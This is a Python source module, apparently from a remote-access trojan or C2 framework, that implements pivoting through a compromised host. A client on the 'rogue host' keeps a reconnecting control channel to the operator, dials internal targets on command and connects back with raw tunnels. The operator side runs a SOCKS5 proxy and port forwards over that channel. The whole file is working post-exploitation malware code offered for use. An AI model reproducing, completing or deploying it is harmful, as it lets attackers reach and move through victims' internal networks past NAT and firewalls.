"""Pivoting over the C2 channel: SOCKS5 and fixed port forwarding.

Why a second connection instead of multiplexing
-----------------------------------------------
A SOCKS proxy on the rogue host is useless when that host sits behind NAT, so
the proxy has to live on the operator side and the traffic has to travel over
the existing C2 path. Interleaving many tunnels into the command socket would
need a demultiplexer, per-stream buffers and a write lock on every byte. This
module sidesteps all of that: one extra TCP connection is opened per stream.

    operator tool -> 127.0.0.1:1080 (SOCKS5, operator side)
                         |
                    PivotHub  --{"t":"open", sid, host, port}-->  control channel
                         |
                   (waits for role=stream)                       client dials target
                         |                                            |
                    stream socket  <---- client connects back --------+


Roles on the wire
-----------------
``{"role": "pivot", ...}``   long-lived control channel for one client
``{"role": "stream", "sid": n, ...}``  one tunnel carrying raw bytes
"""

from __future__ import annotations

import os
import random
import socket
import struct
import threading
from contextlib import suppress

from ratagram_common import ProtocolError, recv_exact, recv_msg, send_msg

CHUNK = 65536
DIAL_TIMEOUT = 20.0
CONTROL_WAIT = 20.0
DEFAULT_SOCKS_PORT = 1080
DEFAULT_BIND = "127.0.0.1"

ROLE_PIVOT = "pivot"
ROLE_STREAM = "stream"


# --------------------------------------------------------------------------- #
# Byte pump
# --------------------------------------------------------------------------- #
def _pump(src, dst):
    """Copy src to dst until src is exhausted, then half-close dst."""
    try:
        while True:
            data = src.recv(CHUNK)
            if not data:
                break
            dst.sendall(data)
    except OSError:
        pass
    finally:
        with suppress(OSError):
            dst.shutdown(socket.SHUT_WR)


def relay(left, right):
    """Pump both directions concurrently, then close both sockets.

    Each direction half-closes on EOF so a protocol that shuts down one side
    (HTTP/1.0, ``nc``) still gets its reply back instead of a reset.
    """
    partner = threading.Thread(target=_pump, args=(left, right), daemon=True)
    partner.start()
    _pump(right, left)
    partner.join(timeout=60)
    for sock in (left, right):
        with suppress(OSError):
            sock.close()


def _read(sock, want: int) -> bytes:
    data = recv_exact(sock, want)
    if len(data) < want:
        raise ProtocolError("peer closed mid-request")
    return data


# --------------------------------------------------------------------------- #
# Client side
# --------------------------------------------------------------------------- #
class PivotClient(threading.Thread):
    """Maintains the control channel and dials targets the server asks for."""

    def __init__(self, connect, client_id: str, token: str = ""):
        super().__init__(daemon=True, name="pivot-client")
        self._connect = connect
        self._id = client_id
        self._token = token
        self._stop = threading.Event()
        self._control = None
        self._control_lock = threading.Lock()
        self._send_lock = threading.Lock()
        self.attempt = 0
        self.last_error = ""

    # -- lifecycle --------------------------------------------------------- #
    def stop(self) -> None:
        self._stop.set()
        with self._control_lock:
            sock, self._control = self._control, None
        if sock is not None:
            with suppress(OSError):
                sock.close()

    def run(self) -> None:
        while not self._stop.is_set():
            try:
                sock = self._connect()
                send_msg(sock, {"role": ROLE_PIVOT, "id": self._id,
                                "token": self._token})
            except Exception as exc:  # noqa: BLE001 - any failure means retry
                self.last_error = str(exc)
                if self._backoff():
                    return
                continue

            self.attempt = 0
            with self._control_lock:
                self._control = sock
            try:
                while not self._stop.is_set():
                    msg = recv_msg(sock)
                    if msg is None:
                        break
                    if isinstance(msg, dict):
                        kind = msg.get("t")
                        if kind == "open":
                            threading.Thread(target=self._serve,
                                             args=(msg,), daemon=True).start()
                        elif kind == "ping":
                            self._send({"t": "pong"})
            except (OSError, ProtocolError) as exc:
                self.last_error = str(exc)
            finally:
                with self._control_lock:
                    if self._control is sock:
                        self._control = None
                with suppress(OSError):
                    sock.close()
            if self._backoff():
                return

    def _backoff(self) -> bool:
        """Sleep before reconnecting. Returns True if we were told to stop."""
        self.attempt += 1
        delay = min(60.0, 2.0 * (2 ** max(0, self.attempt - 1)))
        return self._stop.wait(delay * random.uniform(0.75, 1.25))

    # -- plumbing ---------------------------------------------------------- #
    def _send(self, obj) -> bool:
        with self._control_lock:
            sock = self._control
        if sock is None:
            return False
        with self._send_lock:
            try:
                send_msg(sock, obj)
                return True
            except OSError:
                return False

    def _serve(self, msg) -> None:
        """Dial the requested target and hand the socket to the server."""
        sid = msg.get("sid")
        host = msg.get("host")
        port = msg.get("port")
        try:
            target = socket.create_connection((host, int(port)), timeout=DIAL_TIMEOUT)
            target.settimeout(None)
        except (OSError, ValueError, TypeError) as exc:
            self._send({"t": "err", "sid": sid, "msg": str(exc)})
            return

        try:
            upstream = self._connect()
            send_msg(upstream, {"role": ROLE_STREAM, "id": self._id,
                                "sid": sid, "token": self._token})
            upstream.settimeout(None)
        except Exception as exc:  # noqa: BLE001
            with suppress(OSError):
                target.close()
            self._send({"t": "err", "sid": sid, "msg": str(exc)})
            return

        relay(target, upstream)


# --------------------------------------------------------------------------- #
# Server side broker
# --------------------------------------------------------------------------- #
class PivotHub:
    """Brokers streams for one client between the operator and the rogue host."""

    def __init__(self, client_id: str, log=print):
        self.client_id = client_id
        self._log = log
        self._lock = threading.Lock()
        self._write_lock = threading.Lock()
        self._control = None
        self._ready = threading.Event()
        self._pending = {}
        self._sid = 0
        self._closed = False

    # -- control channel --------------------------------------------------- #
    def attach_control(self, sock) -> None:
        with self._lock:
            previous, self._control = self._control, sock
        if previous is not None:
            with suppress(OSError):
                previous.close()
        self._ready.set()
        threading.Thread(target=self._read_control, args=(sock,), daemon=True).start()

    def _read_control(self, sock) -> None:
        try:
            while True:
                msg = recv_msg(sock)
                if msg is None:
                    break
                if isinstance(msg, dict) and msg.get("t") == "err":
                    with self._lock:
                        slot = self._pending.get(msg.get("sid"))
                    if slot is not None:
                        slot["error"] = msg.get("msg") or "stream failed"
                        slot["event"].set()
        except (OSError, ProtocolError):
            pass
        finally:
            with self._lock:
                if self._control is sock:
                    self._control = None
                slots = list(self._pending.values())
            self._ready.clear()
            for slot in slots:
                slot["error"] = slot["error"] or "pivot control channel closed"
                slot["event"].set()

    def wait_control(self, timeout: float = CONTROL_WAIT) -> bool:
        return self._ready.wait(timeout)

    @property
    def connected(self) -> bool:
        return self._ready.is_set()

    # -- streams ----------------------------------------------------------- #
    def deliver_stream(self, sid, sock) -> bool:
        """Called by the accept loop when a role=stream connection arrives."""
        with self._lock:
            slot = self._pending.get(sid)
        if slot is None:
            with suppress(OSError):
                sock.close()
            return False
        slot["socket"] = sock
        slot["event"].set()
        return True

    def open_stream(self, host: str, port: int, timeout: float = DIAL_TIMEOUT):
        """Ask the client to dial host:port and return the tunnel socket."""
        if not self.wait_control(timeout):
            raise ProtocolError("client has no pivot control channel")
        with self._lock:
            if self._control is None:
                raise ProtocolError("pivot control channel is gone")
            self._sid += 1
            sid = self._sid
            slot = {"event": threading.Event(), "socket": None, "error": None}
            self._pending[sid] = slot
            control = self._control
        try:
            with self._write_lock:
                send_msg(control, {"t": "open", "sid": sid,
                                   "host": host, "port": int(port)})
            slot["event"].wait(timeout)
            if slot["error"]:
                raise ProtocolError(slot["error"])
            if slot["socket"] is None:
                raise ProtocolError("client did not open the stream in time")
            return slot["socket"]
        finally:
            with self._lock:
                self._pending.pop(sid, None)

    def close(self) -> None:
        with self._lock:
            self._closed = True
            control, self._control = self._control, None
            slots = list(self._pending.values())
        self._ready.clear()
        for slot in slots:
            slot["error"] = "pivot stopped"
            slot["event"].set()
        if control is not None:
            with suppress(OSError):
                control.close()


# --------------------------------------------------------------------------- #
# Operator-side front ends
# --------------------------------------------------------------------------- #
class _Frontend(threading.Thread):
    """Shared accept loop for the SOCKS and forward listeners."""

    label = "pivot"

    def __init__(self, hub: PivotHub, port: int, bind: str = DEFAULT_BIND, log=print):
        super().__init__(daemon=True, name="%s-%d" % (self.label, port))
        self.hub = hub
        self.bind = bind
        self.port = int(port)
        self._log = log
        self._stop = threading.Event()
        self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._server.bind((self.bind, self.port))
        self._server.listen(64)
        self._server.settimeout(0.5)

    @property
    def address(self) -> str:
        return "%s:%d" % (self.bind, self.port)

    def run(self) -> None:
        while not self._stop.is_set():
            try:
                conn, addr = self._server.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=self._handle, args=(conn, addr),
                             daemon=True).start()

    def stop(self) -> None:
        self._stop.set()
        with suppress(OSError):
            self._server.close()

    def _handle(self, conn, addr) -> None:  # pragma: no cover - overridden
        with suppress(OSError):
            conn.close()


class Socks5Frontend(_Frontend):
    """Minimal RFC 1928 SOCKS5 CONNECT proxy with optional RFC 1929 auth."""

    label = "socks"

    def __init__(self, hub, port=DEFAULT_SOCKS_PORT, bind=DEFAULT_BIND,
                 username="", password="", log=print):
        super().__init__(hub, port, bind, log)
        self._user = username or os.environ.get("RATAGRAM_SOCKS_USER", "")
        self._pass = password or os.environ.get("RATAGRAM_SOCKS_PASS", "")

    @property
    def address(self) -> str:
        return "%s:%d" % (self.bind, self.port)

    # -- protocol ---------------------------------------------------------- #
    def _handle(self, conn, addr) -> None:
        stream = None
        try:
            conn.settimeout(30)
            if not self._greet(conn):
                return
            target = self._request(conn)
            if target is None:
                return
            host, port = target
            try:
                stream = self.hub.open_stream(host, port)
            except (ProtocolError, OSError) as exc:
                self._reply(conn, 0x05)  # connection refused
                self._log("[pivot] %s -> %s:%d failed: %s" % (addr[0], host, port, exc))
                return
            conn.settimeout(None)
            stream.settimeout(None)
            self._reply(conn, 0x00)
            self._log("[pivot] %s -> %s:%d" % (addr[0], host, port))
            relay(conn, stream)
            stream = None
        except (OSError, ProtocolError):
            pass
        finally:
            if stream is not None:
                with suppress(OSError):
                    stream.close()
            with suppress(OSError):
                conn.close()

    def _greet(self, conn) -> bool:
        head = _read(conn, 2)
        if head[0] != 0x05:
            return False
        methods = _read(conn, head[1])
        if self._user:
            if 0x02 not in methods:
                conn.sendall(b"\x05\xff")  # no acceptable methods
                return False
            conn.sendall(b"\x05\x02")
            return self._auth(conn)
        if 0x00 not in methods:
            conn.sendall(b"\x05\xff")
            return False
        conn.sendall(b"\x05\x00")
        return True

    def _auth(self, conn) -> bool:
        _read(conn, 1)                      # version
        user = _read(conn, _read(conn, 1)[0]).decode("utf-8", "replace")
        given = _read(conn, _read(conn, 1)[0]).decode("utf-8", "replace")
        ok = user == self._user and given == self._pass
        conn.sendall(b"\x01\x00" if ok else b"\x01\x01")
        return ok

    def _request(self, conn):
        ver, cmd, _rsv, atyp = _read(conn, 4)
        if ver != 0x05 or cmd != 0x01:  # CONNECT only
            self._reply(conn, 0x07)
            return None
        if atyp == 0x01:
            host = socket.inet_ntoa(_read(conn, 4))
        elif atyp == 0x03:
            # ATYP 0x03 carries a punycode/ASCII label set on the wire, so an
            # ascii decode is the correct one. The idna codec rejects error
            # handlers ("Unsupported error handling: replace") and would drop
            # every domain-name CONNECT on the floor.
            raw = _read(conn, _read(conn, 1)[0])
            if not raw:
                self._reply(conn, 0x08)
                return None
            try:
                host = raw.decode("ascii")
            except UnicodeDecodeError:
                host = raw.decode("utf-8", "replace")
        elif atyp == 0x04:
            host = socket.inet_ntop(socket.AF_INET6, _read(conn, 16))
        else:
            self._reply(conn, 0x08)
            return None
        port = struct.unpack("!H", _read(conn, 2))[0]
        return host, port

    @staticmethod
    def _reply(conn, code: int) -> None:
        # BND.ADDR/BND.PORT are informational; 0.0.0.0:0 is accepted by clients.
        with suppress(OSError):
            conn.sendall(bytes([0x05, code, 0x00, 0x01]) + b"\x00" * 6)


class ForwardFrontend(_Frontend):
    """Fixed port forward: every local connection becomes a stream to one target."""

    label = "forward"

    def __init__(self, hub, local_port, host, port, bind=DEFAULT_BIND, log=print):
        super().__init__(hub, local_port, bind, log)
        self.host = host
        self.remote_port = int(port)

    def _handle(self, conn, addr) -> None:
        stream = None
        try:
            stream = self.hub.open_stream(self.host, self.remote_port)
            stream.settimeout(None)
            conn.settimeout(None)
            self._log("[forward] %s -> %s:%d" % (addr[0], self.host, self.remote_port))
            relay(conn, stream)
            stream = None
        except (ProtocolError, OSError) as exc:
            self._log("[forward] %s failed: %s" % (addr[0], exc))
        finally:
            if stream is not None:
                with suppress(OSError):
                    stream.close()
            with suppress(OSError):
                conn.close()
